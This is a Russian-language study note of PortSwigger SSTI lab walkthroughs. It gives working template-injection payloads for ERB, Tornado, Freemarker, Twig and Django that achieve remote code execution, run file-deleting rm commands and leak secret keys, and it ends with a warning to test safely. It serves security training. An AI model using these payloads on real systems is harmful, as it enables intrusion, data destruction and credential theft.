---
tags: [portswigger, ssti]
status: reference
note: reference-разбор (не verified-live) — сверить при запуске лаб
updated: 2026-10-27
---

# SSTI — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🧩 SSTI (+ blind / CSTI)|чеклист SSTI]].

## Detect & basic
**Basic SSTI (ERB/Ruby)** — параметр рендерится; `<%= 7*7 %>`→49 → RCE: `<%= system("rm /home/carlos/morale.txt") %>`.
**Code context (Tornado/Python)** — ввод внутри шаблон-выражения (`blog-post-author-display=user.name}}...`); выйти из контекста: `}}{{7*7}}` → затем `{% import os %}{{os.system(...)}}`.

## Identify → exploit по движку
**Known engine, documented exploit (Freemarker)** — `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("rm /home/carlos/...")}`.
**Known engine, docs (Handlebars/NodeJS)** — prototype/require-гаджет для RCE (из HackTricks payload).
**Unknown engine, documented (Django/Jinja)** — определить полиглотом (`{{7*7}}` vs `${7*7}` vs `#{}`), затем движок-специфичный RCE.

## Advanced
**Debug/doc info** — включённый debug (`settings.SECRET_KEY` в Django через `{% debug %}`), читать объекты окружения.
**User-supplied templates (sandbox escape)** — редактирование шаблона письма: обойти sandbox Freemarker/Twig гаджетами (`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` для Twig).
**SSTI в неожиданном контексте (expert)** — через подгружаемый шаблон (имя продукта в email) — blind: вывод в сгенерённом письме, не в HTTP-ответе.

> [!warning] VDP: RCE доказывать **безопасно** — арифметика/чтение неинвазивного (`id`, версия), без деструктива (`rm` только в CTF-лабе, НЕ на реальной цели).
